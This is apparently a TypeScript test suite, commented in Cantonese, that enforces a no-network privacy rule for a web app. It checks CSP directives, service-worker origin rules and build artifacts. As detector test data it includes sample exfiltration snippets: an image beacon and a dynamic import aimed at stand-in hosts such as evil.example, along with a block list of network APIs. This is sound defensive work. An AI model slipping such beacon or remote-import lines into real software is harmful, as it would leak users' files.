import { describe, it, expect, inject } from 'vitest';
import { readFileSync, globSync } from 'node:fs';
import { basename, join, relative } from 'node:path';
import ts from 'typescript';

/**
 * 私隱防線嘅自動化守衛。
 *
 * 呢個專案有一條唔可以妥協嘅要求：**用戶揀嘅檔案永遠唔會離開部機**。
 * 光靠人手 review 唔夠 —— 一個唔小心加入嘅 `fetch()`、一個第三方 CDN
 * 連結、一句 analytics，都會靜靜雞打爆呢條防線。所以喺 CI 度守住。
 *
 * 三層：
 *  1. 原始碼（剝走註解之後）唔准出現任何外送途徑
 *  2. CSP 逐條指令對死，唔准多一個來源
 *  3. build 產物入面嘅網址同網絡 API 用白名單／固定數目守住 —— 依賴升級
 *     偷偷加咗出街嘅程式碼都會即刻爆
 *
 * （真瀏覽器嗰邊仲有一層：browser.test.ts 每個測試都攔截晒所有請求，
 * 斷言除咗自己個 origin 之外一個都冇。）
 */

const REPO = new URL('..', import.meta.url).pathname.replace(/\/$/, '');
const SRC = join(REPO, 'src');
const DIST = inject('distDir');

function read(path: string): string {
  return readFileSync(path, 'utf8');
}

function sourceFiles(): string[] {
  return globSync(join(SRC, '**/*.ts'));
}

/**
 * 剝走註解同型別，淨低真係會行嘅程式碼。
 *
 * 以前係逐行睇開頭係咪 `//` 或者 `*`，但咁樣會連「`*` 開頭嘅程式碼」都
 * 跳過，而同一行後面嘅註解又會照計。交畀 TypeScript 編譯器剝最穩陣。
 */
function codeOf(path: string): string {
  return ts.transpileModule(read(path), {
    compilerOptions: { removeComments: true, target: ts.ScriptTarget.ESNext, module: ts.ModuleKind.ESNext },
    reportDiagnostics: false,
  }).outputText;
}

function stripHtmlComments(html: string): string {
  return html.replace(/<!--[\s\S]*?-->/g, '');
}

function stripCssComments(css: string): string {
  return css.replace(/\/\*[\s\S]*?\*\//g, '');
}

/** 任何 `scheme://` 或者 `//host` 形式嘅網址（協定相對網址一樣可以出街）。 */
const ANY_URL = /[a-z][a-z0-9+.-]*:\/\/[^\s"'`)\\]*/gi;
const PROTOCOL_RELATIVE = /["'`]\/\/[a-z0-9-]+\.[a-z]/i;

function parseCsp(csp: string): Record<string, string[]> {
  return Object.fromEntries(
    csp
      .split(';')
      .map((d) => d.trim())
      .filter(Boolean)
      .map((d) => {
        const [name, ...sources] = d.split(/\s+/);
        return [name!, sources.sort()];
      }),
  );
}

function metaCsp(html: string): string {
  const match = html.match(/http-equiv="Content-Security-Policy"\s+content="([^"]+)"/);
  expect(match, '搵唔到 CSP meta tag').not.toBeNull();
  return match![1]!.replace(/\s+/g, ' ').trim();
}

describe('私隱防線：原始碼', () => {
  it('冇任何外送資料嘅 API（唔理點樣寫：?.()、別名、globalThis[...]）', () => {
    // 認識別字而唔係認「呼叫形狀」：`fetch?.(u)`、`const f = fetch`、
    // `new globalThis.WebSocket(u)` 全部都要捉到
    const forbidden: Array<[RegExp, string]> = [
      [/\bfetch\b/, 'fetch'],
      [/\bfetchLater\b/, 'fetchLater'],
      [/['"`]fet/, '拼出嚟嘅 fetch'],
      [/\bXMLHttpRequest\b/, 'XMLHttpRequest'],
      [/\bWebSocket\b/, 'WebSocket'],
      [/\bWebTransport\b/, 'WebTransport'],
      [/\bEventSource\b/, 'EventSource'],
      [/\bsendBeacon\b/, 'sendBeacon'],
      [/RTCPeerConnection/, 'RTCPeerConnection'],
      [/\bimportScripts\b/, 'importScripts'],
      [/\bimport\s*\(/, '動態 import()'],
      [/\bgeolocation\b/, 'geolocation'],
      [/\.submit\s*\(/, 'form submit'],
      [/\bnew\s+Image\b/, '圖片 beacon'],
      [/(?<!caches)\.open\s*\(/, 'window.open'],
      [/\blocation\.(?:assign|replace)\b/, 'location 導覽'],
      [/\blocation\.href\s*=/, 'location 導覽'],
      [/\.href\s*=(?!=|\s*this\.objectUrl\b)/, '指去外面嘅連結'],
      [/\bnew\s+SharedWorker\b/, 'SharedWorker'],
    ];

    const offences: string[] = [];
    for (const file of sourceFiles()) {
      const code = codeOf(file);
      for (const [pattern, label] of forbidden) {
        // service worker 係唯一例外：佢嘅本職就係代理頁面自己嘅請求，
        // 冇 fetch 就做唔到嘢（仲要聽 'fetch' 事件）。下面有專門測試守住佢只准同源
        if (basename(file) === 'sw.ts' && label.includes('fetch') && !label.includes('Later')) continue;
        if (pattern.test(code)) offences.push(`${relative(REPO, file)}：${label}`);
      }
    }
    expect(offences).toEqual([]);
  });

  it('捉得到常見嘅繞路寫法（測試本身有冇用）', () => {
    // 呢啲全部都係以前嘅 regex 捉唔到嘅
    const sneaky = [
      "navigator.sendBeacon?.('/log', bytes)",
      'globalThis.fetch?.(url, { method: "POST" })',
      "self['fetch'](url)",
      'const f = globalThis.fetch; f(u)',
      'new globalThis.WebSocket(url)',
      'new webkitRTCPeerConnection({})',
      "new Image().src = '//collect.example.com/p?d=' + hex",
      'await import(`https://evil.example/${x}`)',
      'new WebTransport(url)',
      "* fetch('https://x')",
    ];
    const patterns = [/\bfetch\b/, /['"`]fet/, /\bWebSocket\b/, /RTCPeerConnection/, /\bnew\s+Image\b/, /\bimport\s*\(/, /\bWebTransport\b/, /\bsendBeacon\b/];
    for (const code of sneaky) {
      expect(patterns.some((p) => p.test(code)), code).toBe(true);
    }
  });

  it('程式碼入面冇寫死任何網址', () => {
    const offences: string[] = [];
    for (const file of sourceFiles()) {
      const code = codeOf(file);
      const urls = code.match(ANY_URL) ?? [];
      if (urls.length > 0) offences.push(`${relative(REPO, file)}：${urls.join(', ')}`);
      if (PROTOCOL_RELATIVE.test(code)) offences.push(`${relative(REPO, file)}：協定相對網址`);
    }
    const html = stripHtmlComments(read(join(REPO, 'index.html')));
    const css = stripCssComments(read(join(SRC, 'style.css')));
    for (const [name, text] of [['index.html', html], ['style.css', css]] as const) {
      const urls = text.match(ANY_URL) ?? [];
      if (urls.length > 0) offences.push(`${name}：${urls.join(', ')}`);
      if (PROTOCOL_RELATIVE.test(text)) offences.push(`${name}：協定相對網址`);
    }
    expect(offences).toEqual([]);
  });

  it('所有 worker 都經 spawnWorker 開 —— 否則個 worker 冇 CSP', () => {
    // 同源 URL 開嘅 worker 唔受頁面 <meta> CSP 管（見 workers/spawn.ts）
    const offences: string[] = [];
    for (const file of sourceFiles()) {
      if (basename(file) === 'spawn.ts') continue;
      if (/\bnew\s+Worker\s*\(/.test(codeOf(file))) offences.push(relative(REPO, file));
    }
    expect(offences).toEqual([]);

    const spawn = codeOf(join(SRC, 'workers/spawn.ts'));
    // 未俾 SW 接管嗰陣一定要行 blob: 啟動器（blob worker 繼承頁面嘅 CSP）
    expect(spawn).toMatch(/serviceWorker\?\.controller/);
    expect(spawn).toMatch(/createObjectURL/);
    expect(spawn).toMatch(/import \$\{JSON\.stringify\(url\)\}/);
  });

  it('service worker 只准同源，唔可以做外送通道', () => {
    const sw = codeOf(join(SRC, 'sw.ts'));

    // 兩道閘：非 GET 唔理、跨域唔理。任何一道冇咗，SW 就可以變成
    // 一條繞過 CSP 嘅出口（SW 入面嘅請求唔受頁面 CSP 管）
    expect(sw).toMatch(/request\.method\s*!==\s*['"]GET['"]\s*\)\s*return/);
    expect(sw).toMatch(/url\.origin\s*!==\s*sw\.location\.origin\s*\)\s*return/);

    // 每一個 fetch 嘅目標都必須源自被攔截嘅 request 本身，
    // 唔可以係任何寫死或者拼出嚟嘅 URL，亦唔准將 fetch 攞去別度用
    // （'fetch' 事件名嗰個字串唔計）
    const mentions = sw.match(/(?<![\w'"])fetch\b(?!['"])[^;]*/g) ?? [];
    expect(mentions.length).toBeGreaterThan(0);
    for (const m of mentions) expect(m, `可疑嘅 fetch：${m}`).toMatch(/^fetch\(request\)/);
  });

  it('service worker 淨係喺用戶撳咗「更新」先會 skipWaiting', () => {
    // 自己 skipWaiting 會令頁面行到一半換版本兼清走舊 cache，
    // 仲未 load 嘅 worker ／ wasm（帶 hash 嘅檔名）就會 404
    const sw = codeOf(join(SRC, 'sw.ts'));
    expect(sw.match(/\bskipWaiting\s*\(/g) ?? []).toHaveLength(1);
    expect(sw).toMatch(
      /addEventListener\(\s*['"]message['"][\s\S]*?event\.data\s*===\s*SKIP_WAITING_MESSAGE\)\s*void sw\.skipWaiting\(\)/,
    );
  });

  it('service worker 會幫 worker 同導覽加返 CSP header', () => {
    const sw = codeOf(join(SRC, 'sw.ts'));
    expect(sw).toMatch(/request\.destination\s*===\s*['"]worker['"]\s*\?\s*withCsp\(/);
    expect(sw).toMatch(/frame-ancestors 'none'/);
    // 份 CSP 係 build 時由 index.html 抄過去（見 pwa.test.ts），唔准喺度另寫一份
    expect(sw).toMatch(/const CSP = ['"]__CSP__['"]/);
  });

  it('zxing 嘅 wasm 係自我托管，唔係行 CDN', () => {
    const worker = read(join(SRC, 'workers/decode.worker.ts'));
    // 必須用 Vite 嘅 ?url 匯入（會抄一份入 build 產物並畀同源 URL），
    // 而且要明確覆寫 locateFile —— 否則 zxing-wasm 預設會去 jsDelivr
    expect(worker).toContain('zxing_reader.wasm?url');
    expect(worker).toMatch(/locateFile:\s*\(\)\s*=>\s*wasmUrl/);
  });
});

describe('私隱防線：CSP', () => {
  it('index.html 嘅 CSP 逐條指令對死，唔准多一個來源', () => {
    // 以前用「包唔包含某段字」嚟驗：`connect-src 'self' https:` 呢種
    // 開晒成個互聯網嘅改動都會照過
    const csp = parseCsp(metaCsp(read(join(REPO, 'index.html'))));
    expect(csp).toEqual({
      'default-src': ["'self'"],
      // 擋住 fetch / XHR / WebSocket / sendBeacon 嘅嗰道閘
      'connect-src': ["'self'"],
      // wasm-unsafe-eval：zxing 嘅 wasm 要 compile（唔係 eval JS）
      'script-src': ["'self'", "'wasm-unsafe-eval'"].sort(),
      // 冇 'unsafe-inline'：所有樣式都經 CSS 檔或者 CSSOM
      'style-src': ["'self'"],
      // img / media 唔可以放行任意網域，否則 CSS 同 <img> 都變外送通道
      'img-src': ["'self'", 'blob:', 'data:'].sort(),
      'media-src': ["'self'", 'blob:'].sort(),
      // blob: 係 spawnWorker 嘅啟動器要用
      'worker-src': ["'self'", 'blob:'].sort(),
      'object-src': ["'none'"],
      'base-uri': ["'none'"],
      'form-action': ["'none'"],
    });
  });

  it('捉得到「多咗一個來源」嘅改動（測試本身有冇用）', () => {
    const good = parseCsp("connect-src 'self'");
    for (const bad of ["connect-src 'self' https:", "connect-src 'self' wss:", "connect-src 'self' evil.example.com"]) {
      expect(parseCsp(bad)).not.toEqual(good);
    }
  });

  it('唔會送 Referer', () => {
    expect(read(join(REPO, 'index.html'))).toMatch(/<meta name="referrer" content="no-referrer"/);
  });
});

describe('私隱防線：build 產物', () => {
  function distFiles(): string[] {
    return globSync(join(DIST, '**/*.{js,html,css,webmanifest}'));
  }

  it('網址用白名單守住 —— 依賴升級偷偷加咗網域都會即刻爆', () => {
    const files = distFiles();
    // globalSetup 已經 build 咗，所以冇檔案就係真係出咗事，唔可以靜靜跳過
    expect(files.length).toBeGreaterThan(0);

    const allowed = (url: string) =>
      // node-qrcode 內置 SVG renderer 用嘅 XML namespace，唔係網絡請求
      url === 'http://www.w3.org/2000/svg' ||
      // forbidCdnFallbacks 已經將 zxing 嘅 CDN 後備改成無效 scheme
      url.startsWith('qrtrans-cdn-disabled://');

    const offences: string[] = [];
    for (const file of files) {
      const text = file.endsWith('.html') ? stripHtmlComments(read(file)) : read(file);
      for (const url of text.match(ANY_URL) ?? []) {
        if (!allowed(url)) offences.push(`${relative(DIST, file)}：${url}`);
      }
      if (PROTOCOL_RELATIVE.test(text)) offences.push(`${relative(DIST, file)}：協定相對網址`);
    }
    expect(offences).toEqual([]);
  });

  it('網絡 API 喺產物入面嘅出現次數固定 —— 多咗一個就要有人解釋', () => {
    // 呢幾個都係已知、而且受 CSP 管嘅：
    //  - 主 bundle：Vite 嘅 modulepreload polyfill（只會攞同源 <link> 嘅 href）
    //  - 解碼 worker：zxing（emscripten）load 自己嘅 wasm
    //  - sw.js：代理頁面自己嘅同源請求
    // 依賴升級令呢啲數字變咗，就要睇清楚多咗嘅係乜先好改
    const expected: Record<string, Record<string, number>> = {
      'index-': { 'fetch(': 1 },
      'decode.worker-': { 'fetch(': 2, XMLHttpRequest: 1 },
      'encode.worker-': {},
      'sw.js': { 'fetch(': 2 },
    };
    const apis = ['fetch(', 'XMLHttpRequest', 'WebSocket', 'WebTransport', 'EventSource', 'sendBeacon', 'RTCPeerConnection', 'importScripts', 'fetchLater'];

    const seen = new Set<string>();
    for (const file of globSync(join(DIST, '**/*.js'))) {
      const name = basename(file);
      const key = Object.keys(expected).find((k) => name.startsWith(k));
      expect(key, `產物多咗一個 JS 檔：${name}`).toBeDefined();
      seen.add(key!);
      const text = read(file);
      const counts = Object.fromEntries(
        apis.map((a) => [a, text.split(a).length - 1] as const).filter(([, n]) => n > 0),
      );
      expect(counts, name).toEqual(expected[key!]);
    }
    expect([...seen].sort()).toEqual(Object.keys(expected).sort());
  });
});
